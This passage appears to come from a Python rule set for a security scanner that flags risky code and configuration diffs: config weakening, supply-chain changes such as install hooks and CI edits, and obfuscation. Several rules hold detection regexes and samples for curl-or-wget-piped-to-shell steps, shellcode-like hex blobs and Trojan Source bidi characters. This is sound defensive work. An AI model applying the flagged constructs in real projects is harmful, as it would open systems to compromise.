        "language_agnostic_how": "Flattened key access_control_allow_origin, cors_allowed_origins, allow_origins; value list contains a bare *",
        "fields_needed": ["path", "normalised_key", "new_value", "sibling key allow_credentials"],
        "benign_twins": ["allowed_origins: https://app.example.test", "public static asset bucket with * (lower severity)"],
        "source": [SRC_CORS, SRC_CWE942],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(cors_?)?(allow(ed)?_?origins?|access_?control_?allow_?origin|cors_?origins?)$",
            "value_regex": r"(^|,)\s*\*\s*(,|$)",
        },
        "positive_example": {"key": "cors.allowed_origins", "value": "*"},
    },
    {
        "id": "config.open_ingress_cidr",
        "family": "CONFIG_WEAKEN",
        "what": "Ingress or firewall source range opened to 0.0.0.0/0, ::/0, * or Internet",
        "why_risky": "Exposes management ports and data stores to the whole internet",
        "language_agnostic_how": "Flattened key cidr_blocks, source_ranges, source_address_prefix, remote_ip_prefix, allowed_ips, cidr_ip; value contains the any address. Egress paths excluded",
        "fields_needed": ["path", "normalised_key", "new_value", "sibling port fields"],
        "benign_twins": ["egress.cidr_blocks = 0.0.0.0/0 (outbound default)", "cidr_blocks = 10.0.0.0/8"],
        "source": [SRC_CHECKOV, SRC_TRIVY],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(cidr_?blocks?|ipv6_?cidr_?blocks?|cidr_?ip(v6)?|source_?ranges?|ip_?ranges?|source_?address_?prefix(es)?|remote_?ip_?prefix|allowed_?ips?|from_?cidr|ipv4_?range|cidr|ip_?whitelist|ip_?allowlist)$",
            "key_exclude_regex": r"(^|[._])egress([._]|$)",
            "value_regex": r"(^|[,\s])(0\.0\.0\.0/0|::/0|\*|internet|any)(,|\s|$)",
        },
        "positive_example": {"key": "aws_security_group.ingress.cidr_blocks", "value": "0.0.0.0/0"},
    },
    {
        "id": "config.privileged_container",
        "family": "CONFIG_WEAKEN",
        "what": "Container privileged flag set truthy (k8s securityContext, docker compose, ECS task definition)",
        "why_risky": "Privileged containers have host device access and trivially escape to the node",
        "language_agnostic_how": "Flattened key ending in privileged with truthy value",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["privileged: false", "unprivileged_port_start: 0 (sysctl, different key)"],
        "source": [SRC_PSS, SRC_CIS_DOCKER, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {"kind": "kv", "key_regex": r"(^|[._])privileged$", "value_regex": TRUTHY_RE},
        "positive_example": {"key": "spec.containers.security_context.privileged", "value": "true"},
    },
    {
        "id": "config.privilege_escalation_allowed",
        "family": "CONFIG_WEAKEN",
        "what": "allowPrivilegeEscalation set true",
        "why_risky": "Lets setuid binaries gain more privileges than the parent process",
        "language_agnostic_how": "Flattened key allow_privilege_escalation with truthy value",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["allow_privilege_escalation: false"],
        "source": [SRC_PSS, SRC_K8S_CAPS],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {"kind": "kv", "key_regex": r"(^|[._])allow_?privilege_?escalation$", "value_regex": TRUTHY_RE},
        "positive_example": {"key": "security_context.allow_privilege_escalation", "value": "true"},
    },
    {
        "id": "config.host_namespace",
        "family": "CONFIG_WEAKEN",
        "what": "hostNetwork, hostPID, hostIPC truthy, or network_mode host",
        "why_risky": "Shares host namespaces: sniff node traffic, see and signal host processes",
        "language_agnostic_how": "Flattened key host_network, host_pid, host_ipc, network_mode, pid, ipc with truthy or host value",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["host_network: false", "network_mode: bridge"],
        "source": [SRC_PSS, SRC_CIS_DOCKER],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(host_?network|host_?pid|host_?ipc|network_?mode|pid_?mode|ipc_?mode)$",
            "value_regex": r"^(true|yes|on|1|host)$",
        },
        "positive_example": {"key": "spec.host_network", "value": "true"},
    },
    {
        "id": "config.run_as_root",
        "family": "CONFIG_WEAKEN",
        "what": "Container or service user set to uid 0 or root",
        "why_risky": "Root in container widens blast radius of any escape or RCE",
        "language_agnostic_how": "Flattened key run_as_user, run_as_group, user ending a container or service block, value 0 or root",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["run_as_user: 1000", "db.user: app"],
        "source": [SRC_PSS, SRC_CIS_DOCKER],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(run_?as_?user|run_?as_?group|services\.[^.]+\.user|containers?\.user|user)$",
            "value_regex": r"^(0|root)(:(0|root))?$",
        },
        "positive_example": {"key": "spec.security_context.run_as_user", "value": "0"},
    },
    {
        "id": "config.run_as_non_root_false",
        "family": "CONFIG_WEAKEN",
        "what": "runAsNonRoot set false",
        "why_risky": "Removes the kubelet guard that refuses root images",
        "language_agnostic_how": "Flattened key run_as_non_root, falsy value",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["run_as_non_root: true"],
        "source": [SRC_PSS],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {"kind": "kv", "key_regex": r"(^|[._])run_?as_?non_?root$", "value_regex": FALSY_RE},
        "positive_example": {"key": "security_context.run_as_non_root", "value": "false"},
    },
    {
        "id": "config.dangerous_capabilities",
        "family": "CONFIG_WEAKEN",
        "what": "Linux capabilities added: ALL, SYS_ADMIN, NET_ADMIN, SYS_PTRACE, SYS_MODULE, DAC_READ_SEARCH",
        "why_risky": "Each of these is a known container escape or host tampering primitive",
        "language_agnostic_how": "Flattened key capabilities.add or cap_add; value list contains a dangerous capability",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["capabilities.add: NET_BIND_SERVICE", "capabilities.drop: ALL"],
        "source": [SRC_K8S_CAPS, SRC_PSS],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(capabilities\.add|cap_?add)$",
            "value_regex": r"(^|,)\s*(cap_)?(all|sys_admin|net_admin|sys_ptrace|sys_module|dac_read_search|sys_rawio|bpf)\s*(,|$)",
        },
        "positive_example": {"key": "security_context.capabilities.add", "value": "net_bind_service,sys_admin"},
    },
    {
        "id": "config.public_bucket_acl",
        "family": "CONFIG_WEAKEN",
        "what": "Object storage ACL or IAM member made public (public-read, public-read-write, authenticated-read, allUsers, allAuthenticatedUsers)",
        "why_risky": "World readable or writable storage: data exposure or content tampering",
        "language_agnostic_how": "Flattened key acl, canned_acl, x_amz_acl, predefined_acl, member(s), role binding; value is a public grant",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["acl: private", "acl: bucket-owner-full-control"],
        "source": [SRC_S3_ACL, SRC_GCS_PUBLIC, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(acl|canned_?acl|x_?amz_?acl|predefined_?acl|predefined_?default_?object_?acl|default_?acl|members?|entity|principals?)$",
            "value_regex": r"(^|[,\s])(public[_-]?read([_-]?write)?|authenticated[_-]?read|allusers|allauthenticatedusers|publicread(write)?)(,|\s|$)",
        },
        "positive_example": {"key": "aws_s3_bucket_acl.acl", "value": "public-read"},
    },
    {
        "id": "config.block_public_access_off",
        "family": "CONFIG_WEAKEN",
        "what": "S3 Block Public Access style guard turned off, or public network access turned on for a managed data service",
        "why_risky": "Removes the account level guard that stops accidental public grants",
        "language_agnostic_how": "Flattened key block_public_acls, block_public_policy, ignore_public_acls, restrict_public_buckets falsy",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["block_public_acls = true"],
        "source": [SRC_S3_BPA, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(block_?public_?(acls?|policy)|ignore_?public_?acls|restrict_?public_?buckets)$",
            "value_regex": FALSY_RE,
        },
        "positive_example": {"key": "aws_s3_bucket_public_access_block.block_public_acls", "value": "false"},
    },
    {
        "id": "config.publicly_accessible",
        "family": "CONFIG_WEAKEN",
        "what": "Database or compute set publicly accessible (publicly_accessible, public_network_access_enabled, associate_public_ip_address, map_public_ip_on_launch)",
        "why_risky": "Puts a data store or host on the internet",
        "language_agnostic_how": "Flattened key from the public exposure lexicon with truthy value",
        "fields_needed": ["path", "normalised_key", "new_value"],
        "benign_twins": ["publicly_accessible = false"],
        "source": [SRC_CHECKOV, SRC_TRIVY],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(publicly_?accessible|public_?network_?access(_?enabled)?|associate_?public_?ip_?address|map_?public_?ip_?on_?launch|public_?ip_?enabled)$",
            "value_regex": r"^(true|yes|on|1|enabled?)$",
        },
        "positive_example": {"key": "aws_db_instance.publicly_accessible", "value": "true"},
    },
    {
        "id": "config.logging_audit_disabled",
        "family": "CONFIG_WEAKEN",
        "what": "Logging, audit logging, access logs, flow logs or CloudTrail turned off",
        "why_risky": "Blinds detection and forensics; a classic pre-attack step (CWE-778)",
        "language_agnostic_how": "Flattened key from the logging lexicon (optionally suffixed _enabled) with falsy value",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["audit_log_enabled: true", "verbose_logging: false in a CLI tool (verbosity only)"],
        "source": [SRC_CWE778, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|\.)(logging|audit|audit_?log(s|ging)?|access_?log(s|ging)?|enable_?(audit_?)?logging|log_?enabled|is_?logging|enable_?log_?file_?validation|cloudtrail|flow_?logs?|trail)(_?enabled)?$",
            "value_regex": FALSY_RE,
        },
        "positive_example": {"key": "aws_cloudtrail.enable_logging", "value": "false"},
    },
    {
        "id": "config.encryption_disabled",
        "family": "CONFIG_WEAKEN",
        "what": "Encryption at rest or in transit disabled (encrypted false, storage_encrypted false, sslmode disable, require_ssl false)",
        "why_risky": "Plaintext data at rest or on the wire (CWE-311)",
        "language_agnostic_how": "Flattened key from the encryption lexicon; value falsy or a weak mode (disable, allow, prefer, plaintext)",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["storage_encrypted = true", "sslmode = verify-full"],
        "source": [SRC_CWE311, SRC_PG_SSL, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(encrypt(ed|ion)?|encryption_?enabled|storage_?encrypted|enable_?encryption|encrypt_?at_?rest|encryption_?at_?rest|at_?rest_?encryption_?enabled|transit_?encryption_?enabled|require_?ssl|ssl_?enforcement(_?enabled)?|enforce_?ssl|ssl_?mode|sslmode|use_?ssl|tls_?enabled|ssl_?enabled)$",
            "value_regex": r"^(false|no|n|off|0|disabled?|none|plaintext|allow|prefer)$",
        },
        "positive_example": {"key": "database.sslmode", "value": "disable"},
    },
    {
        "id": "config.password_min_length_reduced",
        "family": "CONFIG_WEAKEN",
        "what": "Minimum password length set below 12, or reduced relative to the old value",
        "why_risky": "Weak password policy (CWE-521); NIST SP 800-63B requires at least 8 and recommends longer",
        "language_agnostic_how": "Flattened key from the password length lexicon; numeric value compared to threshold and to old_value from the diff",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["minimum_password_length = 14", "min_length: 3 for a username field (key lacks password)"],
        "source": [SRC_NIST_63B, SRC_CWE521, SRC_CHECKOV],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(min(imum)?_?password_?length|password_?min(imum)?_?length|password_?min_?len|pwd_?min_?len|password[._]min_?length|minlen)$",
            "value_regex": r"^([0-9]|1[01])$",
        },
        "value_predicate_extra": "also fire when new_value < old_value even if new_value >= 12",
        "positive_example": {"key": "aws_iam_account_password_policy.minimum_password_length", "value": "6"},
    },
    {
        "id": "config.cookie_csrf_protection_off",
        "family": "CONFIG_WEAKEN",
        "what": "Secure or HttpOnly cookie flags, or CSRF protection, turned off",
        "why_risky": "Session theft over plaintext or via script (CWE-614, CWE-1004); cross site request forgery (CWE-352)",
        "language_agnostic_how": "Flattened key from the cookie and CSRF lexicon, falsy value",
        "fields_needed": ["path", "normalised_key", "old_value", "new_value"],
        "benign_twins": ["session_cookie_secure: true", "csrf_trusted_origins: https://app.example.test"],
        "source": [SRC_CWE614, SRC_CWE1004, SRC_CWE352],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "kv",
            "key_regex": r"(^|[._])(session_?cookie_?secure|csrf_?cookie_?secure|cookie_?secure|secure_?cookies?|cookie_?http_?only|session_?cookie_?http_?only|http_?only|httponly|csrf(_?enabled|_?protection)?|xsrf(_?enabled)?|enable_?csrf)$",
            "value_regex": FALSY_RE,
        },
        "positive_example": {"key": "session.cookie_secure", "value": "false"},
    },

    # ======================= SUPPLY_CHAIN =======================
    {
        "id": "supply.registry_source_changed",
        "family": "SUPPLY_CHAIN",
        "what": "Package registry, index URL, mirror, repository, source or replace directive added or changed in any ecosystem manifest or package manager config",
        "why_risky": "Redirects dependency resolution to an attacker controlled host or enables dependency confusion",
        "language_agnostic_how": "Manifest file name regex plus a generic directive lexicon (registry, index-url, extra-index-url, trusted-host, source, <repository>, <mirror>, maven { url }, [source.x], replace => , packageSource add key=). Engine then compares URL hosts against the per repo baseline host set",
        "fields_needed": ["path", "added_line", "removed_line", "url_hosts_added", "repo_registry_host_baseline"],
        "benign_twins": ["plain version bump in requirements.txt", "package named registry-ui in package.json", "switch from http to https of the same host (engine down ranks same host)"],
        "source": [SRC_PIP_INDEX, SRC_DEP_CONFUSION, SRC_GOMOD_REPLACE, SRC_SLSA],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "path_line",
            "path_regex": MANIFEST_PATH_RE,
            "line_regex": r"(\b(registry|index[-_]?url|extra[-_]?index[-_]?url|find[-_]?links|trusted[-_]?host|npmRegistryServer|registry[-_]?url)\b[\"']?\s*[:=]|^\s*--(extra-)?index-url\b|^\s*-i\s+https?://|^\s*source\s+[\"']https?://|<(url|repository|mirror|mirrorOf)>|\bmaven\s*\{\s*url|\burl\s*[=(]\s*(uri\s*\()?[\"']https?://|\[source\.[^\]]+\]|\[registries\.|^\s*replace\s+\S+.*=>|<add\s+key=)",
        },
        "positive_example": {"path": ".npmrc", "line": "registry=https://npm.mirror.example.test/"},
    },
    {
        "id": "supply.lockfile_without_manifest",
        "family": "SUPPLY_CHAIN",
        "what": "Lockfile changed while its companion manifest in the same directory did not change",
        "why_risky": "Lockfile only edits can swap resolved URLs or integrity hashes unnoticed; reviewers rarely read lockfiles",
        "language_agnostic_how": "Changed path set only: LOCKFILE_MANIFESTS maps lockfile basename to manifest basenames; also diff resolved URL hosts inside the lockfile as plain text",
        "fields_needed": ["changed_paths", "lockfile_resolved_hosts_old", "lockfile_resolved_hosts_new", "author_is_bot"],
        "benign_twins": ["npm audit fix or dependabot security update that only touches the lockfile (down rank when author is a known bot and hosts unchanged)", "lockfile and manifest changed together"],
        "source": [SRC_SLSA, SRC_OSSF_SCORECARD],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "lockfile_pair"},
        "positive_example": {"changed_paths": ["web/package-lock.json"]},
    },
    {
        "id": "supply.install_hook_added",
        "family": "SUPPLY_CHAIN",
        "what": "Install time hook added to a manifest: npm preinstall/install/postinstall/prepare, composer post-install-cmd, setuptools cmdclass, MSBuild Exec or BeforeTargets, Maven exec or antrun plugin, Gradle Exec or commandLine, gemspec extensions, Cargo build = script",
        "why_risky": "Runs arbitrary code on every developer and CI machine that installs the package (ATT&CK T1195.002)",
        "language_agnostic_how": "Manifest file name regex plus a hook key lexicon on added lines",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["scripts.test or scripts.build added", "prepare: husky install (common, but still surfaced at low severity by the engine)"],
        "source": [SRC_NPM_SCRIPTS, SRC_COMPOSER_SCRIPTS, SRC_MSBUILD_EXEC, SRC_CARGO_BUILD, SRC_ATTACK_T1195],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "path_line",
            "path_regex": MANIFEST_PATH_RE,
            "line_regex": r"(\"(pre|post)?install\"\s*:|\"prepare\"\s*:|\"prepublish\"\s*:|\"(pre|post)-(install|update)-cmd\"\s*:|\"post-autoload-dump\"\s*:|\bcmdclass\b|^\s*build\s*=\s*[\"']|<Exec\s|\b(Before|After)Targets\s*=|exec-maven-plugin|maven-antrun-plugin|\bcommandLine\b|\.extensions\s*(<<|=)|\btype\s*:\s*Exec\b|\btasks\.register<Exec>)",
        },
        "positive_example": {"path": "package.json", "line": "    \"postinstall\": \"node scripts/setup.js\","},
    },
    {
        "id": "supply.build_script_file_added",
        "family": "SUPPLY_CHAIN",
        "what": "New build or install script file added: build.rs, setup.py, extconf.rb, binding.gyp, Makefile.PL, conanfile.py, install.sh, install.ps1",
        "why_risky": "These files execute during dependency build or install",
        "language_agnostic_how": "File name regex on paths with change_type added",
        "fields_needed": ["path", "change_type"],
        "benign_twins": ["existing setup.py modified (not added)", "src/build_utils.rs added"],
        "source": [SRC_CARGO_BUILD, SRC_ATTACK_T1195],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "path_line",
            "path_regex": r"(^|/)(build\.rs|setup\.py|extconf\.rb|binding\.gyp|Makefile\.PL|Build\.PL|conanfile\.py|install\.(sh|ps1|bat|cmd)|postinstall\.(js|sh))$",
            "change_type": "added",
        },
        "positive_example": {"path": "crates/core/build.rs", "change_type": "added"},
    },
    {
        "id": "supply.ci_pipeline_edit",
        "family": "SUPPLY_CHAIN",
        "what": "CI pipeline definition changed (GitHub Actions, GitLab CI, Jenkinsfile, Azure Pipelines, CircleCI, Bitbucket, Travis, Drone, Buildkite, Cloud Build, CodeBuild, Tekton)",
        "why_risky": "Pipelines hold deploy credentials and signing keys; an edit can exfiltrate secrets or alter artifacts",
        "language_agnostic_how": "Path regex only; severity raised by the ci_risky_construct signal and by author novelty",
        "fields_needed": ["path", "author", "author_path_history"],
        "benign_twins": ["docs/ci-guide.md edited", "routine version bump of a pinned action by a bot"],
        "source": [SRC_GHA_HARDEN, SRC_SLSA, SRC_SOLARWINDS],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "path_line", "path_regex": CI_PATH_RE},
        "positive_example": {"path": ".github/workflows/release.yml"},
    },
    {
        "id": "supply.ci_risky_construct",
        "family": "SUPPLY_CHAIN",
        "what": "Risky CI constructs added: pull_request_target or workflow_run triggers, write-all or id-token write permissions, secrets inherit, untrusted github.event fields interpolated into run, curl or wget piped to a shell, ACTIONS_ALLOW_UNSECURE_COMMANDS",
        "why_risky": "Known pwn request and script injection patterns that hand secrets to untrusted code",
        "language_agnostic_how": "CI path regex plus line lexicon; works for any CI vendor text",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["on: pull_request", "permissions: contents: read"],
        "source": [SRC_GHA_PWN, SRC_GHA_HARDEN],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "path_line",
            "path_regex": CI_PATH_RE,
            "line_regex": r"(pull_request_target|\bworkflow_run\b|permissions\s*:\s*write-all|\bid-token\s*:\s*write|secrets\s*:\s*inherit|\$\{\{\s*github\.event\.(issue|pull_request|comment|review|head_commit|discussion)\.[a-z_.]*(title|body|message|name|ref|label|email)|\b(curl|wget)\b[^|\n]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|ACTIONS_ALLOW_UNSECURE_COMMANDS)",
        },
        "positive_example": {"path": ".github/workflows/ci.yml", "line": "on: pull_request_target"},
    },
    {
        "id": "supply.pin_removed",
        "family": "SUPPLY_CHAIN",
        "what": "Exact version pin, commit SHA pin, image digest, or hash check removed or replaced by a floating range",
        "why_risky": "Floating versions let a compromised upstream release flow in automatically",
        "language_agnostic_how": "Pair removed and added lines for the same dependency token; removed line matches the pin lexicon, added line does not",
        "fields_needed": ["path", "removed_line", "added_line", "dependency_token"],
        "benign_twins": ["requests==2.31.0 bumped to requests==2.32.3", "action SHA bumped to another SHA"],
        "source": [SRC_PIP_HASH, SRC_OSSF_SCORECARD, SRC_DOCKER_DIGEST],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "pin_removed",
            "pinned_regex": r"(==\s*v?\d[\w.]*|===|@[0-9a-f]{40}\b|@sha256:[0-9a-f]{64}\b|--hash[=\s]sha(256|384|512):|\"integrity\"\s*:|\bh1:[A-Za-z0-9+/=]{20,}|=\s*[\"']=\s*\d|[\"']\d+\.\d+\.\d+[\"']|@v?\d+\.\d+\.\d+\b|:\d+\.\d+\.\d+\b|\bversion\s*=\s*[\"']\d+\.\d+\.\d+[\"'])",
        },
        "positive_example": {"removed_line": "requests==2.31.0", "added_line": "requests>=2.0"},
    },
    {
        "id": "supply.dependency_from_vcs_or_url",
        "family": "SUPPLY_CHAIN",
        "what": "Dependency pulled from a git URL, raw tarball URL or local path outside the repo instead of a registry",
        "why_risky": "Bypasses registry provenance and integrity metadata; the ref can be moved",
        "language_agnostic_how": "Manifest file name regex plus URL shape lexicon (git+https, github:, git = , tarball extensions, file:.. , path = ..)",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["homepage or repository metadata URL in package.json"],
        "source": [SRC_SLSA, SRC_OSSF_SCORECARD],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "path_line",
            "path_regex": MANIFEST_PATH_RE,
            "line_regex": r"(git\+(https?|ssh)://|\bgithub:[\w.-]+/|\bgit\s*=\s*[\"']|https?://[^\s\"']+\.(tgz|tar\.gz|whl|zip|gem|nupkg|jar|crate)\b|\bfile:\.\.|\bpath\s*=\s*[\"']\.\.)",
        },
        "positive_example": {"path": "package.json", "line": "    \"left-pad\": \"git+https://git.example.test/x/left-pad.git\","},
    },
    {
        "id": "supply.submodule_url_changed",
        "family": "SUPPLY_CHAIN",
        "what": "Git submodule url added or changed",
        "why_risky": "Submodules pull code from a separate origin at a pinned commit; a changed URL swaps the origin",
        "language_agnostic_how": "Path .gitmodules plus url = line",
        "fields_needed": ["path", "added_line", "removed_line"],
        "benign_twins": ["path = vendor/lib line edited"],
        "source": [SRC_GIT_SUBMODULE],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "path_line", "path_regex": r"(^|/)\.gitmodules$", "line_regex": r"^\s*url\s*="},
        "positive_example": {"path": ".gitmodules", "line": "\turl = https://git.example.test/other/lib.git"},
    },
    {
        "id": "supply.container_base_unpinned",
        "family": "SUPPLY_CHAIN",
        "what": "Container base image referenced without an immutable sha256 digest",
        "why_risky": "Tags are mutable; the image can change under the same name",
        "language_agnostic_how": "Dockerfile or Containerfile name regex plus FROM line without @sha256 digest",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["FROM scratch", "FROM image@sha256:<digest>", "FROM builder AS final (earlier stage name, engine resolves stage names)"],
        "source": [SRC_DOCKER_DIGEST, SRC_OSSF_SCORECARD],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "path_line",
            "path_regex": r"(^|/)(Dockerfile[^/]*|Containerfile[^/]*|[^/]+\.dockerfile)$",
            "line_regex": r"^\s*FROM\s+(?:--platform=\S+\s+)?(?!scratch\b)(?!\S+@sha256:[0-9a-f]{64})\S+",
        },
        "positive_example": {"path": "Dockerfile", "line": "FROM python:3.12-slim"},
    },
    {
        "id": "supply.new_dependency_name_anomaly",
        "family": "SUPPLY_CHAIN",
        "what": "New dependency whose name is within edit distance 1 or 2 of a popular package, or an unscoped name matching an internal naming convention",
        "why_risky": "Typosquatting and dependency confusion",
        "language_agnostic_how": "Token level: dependency names extracted from added manifest lines by a generic name pattern, compared with a popular name list and the repo's internal prefix list. No ecosystem parser",
        "fields_needed": ["path", "added_line", "dependency_token", "popular_names_list", "internal_prefixes"],
        "benign_twins": ["legitimate sibling packages with similar names (e.g. a -core and -cli pair) already in the baseline"],
        "source": [SRC_DEP_CONFUSION, SRC_ATTACK_T1195],
        "rule_style": False,
    },

    # ======================= OBFUSCATION =======================
    {
        "id": "obf.long_base64_blob",
        "family": "OBFUSCATION",
        "what": "Base64 run of 240+ chars with high entropy in a non binary, non data file",
        "why_risky": "Embedded payloads (ATT&CK T1027) are the typical carrier for staged malware, as in the xz backdoor test files",
        "language_agnostic_how": "Character class regex plus Shannon entropy gate; data and lock paths excluded",
        "fields_needed": ["path", "added_line", "match_entropy"],
        "benign_twins": ["long run of a single repeated char (padding)", "sha512 integrity string in a lockfile (short)", "inline data: URI image in CSS (engine down ranks data: prefix)"],
        "source": [SRC_ATTACK_T1027, SRC_XZ],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"(?:[A-Za-z0-9+/]{4}){60,}(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?",
            "min_entropy": 4.5,
            "entropy_group": 0,
            "path_exclude_regex": r"\.(lock|svg|ipynb|pem|crt|snap)$|lock\.(json|yaml)$",
        },
        "positive_example": {"line": "payload = \"AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8gISIjJCUmJygpKissLS4vMDEyMzQ1Njc4OTo7PD0+P0BBQkNERUZHSElKS0xNTk9QUVJTVFVWV1hZWltcXV5fYGFiY2RlZmdoaWprbG1ub3BxcnN0dXZ3eHl6e3x9fn+AgYKDhIWGh4iJiouMjY6PkJGSk5SVlpeYmZqbnJ2en6ChoqOkpaanqKmqq6ytrq+wsbKz\"", "path": "src/loader.py"},
    },
    {
        "id": "obf.long_hex_blob",
        "family": "OBFUSCATION",
        "what": "Long hex encoded byte strings: 32+ \\xNN escapes, 32+ 0xNN array items, or a 200+ char bare hex run",
        "why_risky": "Shellcode and encoded payload carriers across C, Python, JS, PowerShell and shell",
        "language_agnostic_how": "Three escape shapes cover nearly every language's byte literal syntax",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["a single sha256 hex digest", "test vectors in a crypto test path (down ranked by path class)"],
        "source": [SRC_ATTACK_T1027],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"(?:\\x[0-9a-fA-F]{2}){32,}|(?:0x[0-9a-fA-F]{2}\s*,\s*){32,}|\b[0-9a-fA-F]{200,}\b",
        },
        "positive_example": {"line": "buf = b\"" + r"\x90" * 40 + "\""},
    },
    {
        "id": "obf.high_entropy_literal",
        "family": "OBFUSCATION",
        "what": "Quoted literal of 40+ token chars with Shannon entropy at or above 4.5 bits per char",
        "why_risky": "Encrypted or packed payloads, keys and staged config",
        "language_agnostic_how": "Any quote char used by any language (\", ', backtick) around a token run; entropy computed on the inner text",
        "fields_needed": ["path", "added_line", "literal_entropy"],
        "benign_twins": ["long snake_case English identifier string", "UUID", "integrity hash inside a lockfile path"],
        "source": [SRC_DETECT_SECRETS, SRC_ATTACK_T1027],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"[\"'`]([A-Za-z0-9+/=_\-]{40,})[\"'`]",
            "min_entropy": 4.5,
            "entropy_group": 1,
            "path_exclude_regex": r"\.(lock|svg|snap)$|lock\.(json|yaml)$|(^|/)go\.sum$",
        },
        "positive_example": {"line": "k = \"AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8gISIjJCUmJygpKiss\"", "path": "src/a.js"},
    },
    {
        "id": "obf.minified_line_in_source",
        "family": "OBFUSCATION",
        "what": "Single added line of 1000+ chars in a file that is not minified, generated, vendored or data",
        "why_risky": "Hides logic past the right edge of review tools; common in injected loaders",
        "language_agnostic_how": "Line length only, path exclusion for known generated and data shapes; engine also compares to the file's median line length",
        "fields_needed": ["path", "added_line_length", "file_median_line_length"],
        "benign_twins": ["dist/app.min.js", "a long JSON fixture line"],
        "source": [SRC_ATTACK_T1027],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "line_length",
            "min_line_length": 1000,
            "path_exclude_regex": GENERATED_OR_VENDORED_PATH_RE + r"|\.(json|csv|tsv|svg|ipynb|snap|txt|md|xml|html?)$",
        },
        "positive_example": {"path": "src/util.js", "line_length": 4000},
    },
    {
        "id": "obf.bidi_control_chars",
        "family": "OBFUSCATION",
        "what": "Unicode bidirectional override or isolate characters (U+202A to U+202E, U+2066 to U+2069) in source",
        "why_risky": "Trojan Source (CVE-2021-42574): code renders differently from how compilers read it",
        "language_agnostic_how": "Code point class regex over decoded text; independent of language",
        "fields_needed": ["path", "added_line", "codepoints"],
        "benign_twins": ["right to left mark U+200F in a translation file (not an override or isolate)", "Hebrew text in a string"],
        "source": [SRC_TROJAN, SRC_CVE_BIDI, SRC_GH_BIDI],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"[\u202a-\u202e\u2066-\u2069]"},
        "positive_example": {"line": "access_level = \"user\u202e \u2066// Check if admin\u2069 \u2066\""},
    },
    {
        "id": "obf.zero_width_in_identifier",
        "family": "OBFUSCATION",
        "what": "Zero width space, joiner, non joiner, word joiner or BOM inside an identifier like token",
        "why_risky": "Creates visually identical but distinct identifiers or hides tokens from review",
        "language_agnostic_how": "Invisible code point flanked by word chars; BOM at file start and emoji ZWJ sequences are not flanked by word chars",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["BOM at start of file", "emoji ZWJ sequence in a markdown string"],
        "source": [SRC_TR39, SRC_TROJAN],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "line_regex", "regex": r"(?<=\w)[\u200b-\u200d\u2060\ufeff](?=\w)"},
